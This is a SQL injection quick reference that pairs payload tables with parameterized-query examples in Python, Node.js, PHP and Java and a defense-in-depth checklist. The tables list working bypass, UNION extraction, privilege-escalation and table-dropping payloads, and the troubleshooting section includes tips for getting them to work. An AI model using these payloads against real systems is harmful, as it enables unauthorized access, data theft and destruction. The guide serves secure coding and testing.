# SQL Injection Quick Reference

## Common Payloads

### Authentication Bypass

| Payload | Purpose |
|---------|---------|
| `admin' --` | Comment out password check |
| `' OR '1'='1` | Always true condition |
| `' OR 1=1 --` | Bypass with comment |
| `' OR 'a'='a` | String comparison bypass |
| `admin' #` | MySQL comment bypass |

### Data Extraction

| Payload | Purpose |
|---------|---------|
| `%' OR '1'='1` | LIKE-based extraction |
| `' UNION SELECT username, password FROM users --` | Union-based extraction |
| `' UNION SELECT NULL, NULL FROM users --` | Union technique (column matching) |
| `'; SELECT * FROM users --` | Stacked queries (if supported) |

### Data Modification

| Payload | Purpose |
|---------|---------|
| `1 OR 1=1` | Destructive OR condition |
| `'; UPDATE users SET is_admin=1 --` | Privilege escalation |
| `'; DELETE FROM users WHERE '1'='1` | Data destruction |
| `1; DROP TABLE users; --` | Table destruction |

### Blind SQL Injection

| Payload | Purpose |
|---------|---------|
| `1' AND '1'='1` | Boolean-based blind |
| `1' AND '1'='2` | Boolean-based blind (false) |
| `1' AND SLEEP(5) --` | Time-based blind |
| `1' AND (SELECT COUNT(*) FROM users) > 0 --` | Count-based blind |

## Quick Defense Patterns

### Python - Flask + SQLAlchemy (ORM)
```python
# ✅ Protected
user = User.query.filter_by(username=username).first()

# ✅ Protected - Raw SQL with parameters
query = text("SELECT * FROM users WHERE id = :id")
result = db.session.execute(query, {"id": user_id})
```

### Python - Raw SQL (If necessary)
```python
# ❌ Vulnerable
query = f"SELECT * FROM users WHERE id = {user_id}"

# ✅ Protected
query = "SELECT * FROM users WHERE id = ?"
cursor.execute(query, (user_id,))
```

### Node.js - Sequelize (ORM)
```javascript
// ✅ Protected
const user = await User.findOne({ where: { username: username } });

// ❌ Vulnerable
const user = await sequelize.query(`SELECT * FROM users WHERE username = '${username}'`);
```

### Node.js - mysql2/promise
```javascript
// ✅ Protected - Parameterized
const [rows] = await connection.execute('SELECT * FROM users WHERE id = ?', [userId]);

// ❌ Vulnerable
const query = `SELECT * FROM users WHERE id = ${userId}`;
```

### PHP - PDO (Prepared Statements)
```php
// ✅ Protected
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);

// ❌ Vulnerable
$query = "SELECT * FROM users WHERE username = '$username'";
mysqli_query($connection, $query);
```

### Java - Hibernate/JPA
```java
// ✅ Protected - Named parameters
Query query = session.createQuery("FROM User WHERE username = :username");
query.setParameter("username", username);
User user = (User) query.uniqueResult();

// ✅ Protected - Prepared statement
String sql = "SELECT * FROM users WHERE id = ?";
PreparedStatement stmt = conn.prepareStatement(sql);
stmt.setInt(1, userId);
```

## Input Validation Checklist

- [ ] Validate input type (string, integer, email, etc.)
- [ ] Check maximum length
- [ ] Verify format (regex patterns)
- [ ] Whitelist allowed characters
- [ ] Type cast to expected type
- [ ] Reject if validation fails
- [ ] Log suspicious attempts
- [ ] Rate limit on failures

## Common Vulnerable Patterns

### Pattern 1: String Concatenation
```python
# ❌ VULNERABLE
query = "SELECT * FROM users WHERE id = " + user_id
```

### Pattern 2: String Formatting
```python
# ❌ VULNERABLE
query = f"SELECT * FROM users WHERE id = {user_id}"
query = "SELECT * FROM users WHERE id = %s" % user_id
```

### Pattern 3: String .format()
```python
# ❌ VULNERABLE
query = "SELECT * FROM users WHERE username = '{}'".format(username)
```

### Pattern 4: f-strings
```python
# ❌ VULNERABLE
query = f"SELECT * FROM users WHERE username = '{username}'"
```

## Type Casting for Protection

### Numeric Fields
```python
# ✅ Protected - Force integer type
user_id = int(user_id)  # Raises ValueError if not numeric
query = f"SELECT * FROM users WHERE id = {user_id}"
```

### String Fields
```python
# ✅ Protected - Validate and limit
if isinstance(username, str) and 0 < len(username) <= 50:
    # Use with parameterized query
    query = text("SELECT * FROM users WHERE username = :username")
```

## Database User Privileges

### ✅ Recommended - Minimal Privileges
```sql
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app_user'@'localhost';
-- No ALTER, DROP, CREATE, GRANT permissions
```

### ❌ Dangerous - Full Privileges
```sql
GRANT ALL ON *.* TO 'app_user'@'localhost';
-- Allows database destruction
```

## Testing Payloads for Your App

### Safety-First Testing
1. Test with `'` character first
2. Use payloads that SELECT (not DELETE)
3. Test locally only
4. Don't expose sensitive data
5. Document results

### Example Test Sequence
```
1. Search term: ' 
   → Check for SQL error

2. Search term: %' OR '1'='1
   → Check if all records return

3. Search term: %' AND '1'='2
   → Check if no records return

4. Username: admin' --
   Password: anything
   → Check if login succeeds
```

## Defense Layers (Defense in Depth)

### Layer 1: Input Validation
- Type checking
- Length validation
- Format verification
- Character whitelisting

### Layer 2: Parameterized Queries
- ORM usage preferred
- Prepared statements
- Placeholders instead of concatenation

### Layer 3: Type Casting
- Force numeric types for IDs
- Validate formats
- Reject unexpected types

### Layer 4: Least Privilege
- Limited database user permissions
- Minimal required access
- Separate read/write accounts

### Layer 5: Error Handling
- Generic error messages
- No SQL details to users
- Detailed logging internally

### Layer 6: Web Application Firewall
- Pattern matching for payloads
- Rate limiting
- Behavior monitoring
- Anomaly detection

## Quick Troubleshooting

| Problem | Solution |
|---------|----------|
| SQL injection still works | Check if using parameterized queries |
| Error about column count | UNION needs matching column count |
| Time-based blind slow | Use shorter delays (1 second) |
| Getting NULL results | Adjust data type in UNION |
| Can't extract comments | Try different comment syntax (-- vs #) |

## Key Takeaways

1. **Never trust user input** - Always validate and parameterize
2. **Use ORM when possible** - Automatic protection and cleaner code
3. **Parameterized queries** - Separates code from data
4. **Type validation** - Force expected data types
5. **Least privilege** - Minimize damage if injection succeeds
6. **Multiple layers** - Defense in depth catches bypasses
7. **Test thoroughly** - Test payloads against your app
8. **Keep learning** - Vulnerabilities evolve, stay updated

## Resources

- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- CWE-89: https://cwe.mitre.org/data/definitions/89.html
- PortSwigger Web Security: https://portswigger.net/web-security/sql-injection
- HackTricks: https://book.hacktricks.xyz/pentesting-web/sql-injection

